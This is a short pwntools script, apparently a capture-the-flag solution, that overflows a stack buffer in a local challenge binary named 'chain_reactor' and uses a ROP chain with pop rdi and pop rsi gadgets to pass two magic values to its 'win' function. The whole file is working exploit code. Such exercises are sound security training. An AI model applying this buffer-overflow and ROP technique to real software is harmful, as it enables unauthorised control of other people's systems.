#!usr/bin/env python3
from pwn import * 

context.binary= elf = ELF("./chain_reactor",checksec=False)

p = process(elf.path)

offset_rip = 72 

code1 = 0xc0ffee
code2 = 0xbadc0de

pop_rdi = 0x000000000040121f
pop_rsi = 0x0000000000401221
ret_align = 0x000000000040101a
win_address = elf.sym.win


p.recvuntil(b"[chain-reactor] Enter activation codes: ")

payload= flat(
    b"A" * offset_rip,
    p64(ret_align),
    p64(pop_rdi),
    p64(code1),
    p64(pop_rsi),
    p64(code2),
    p64(win_address)
)

p.send(payload)
p.interactive()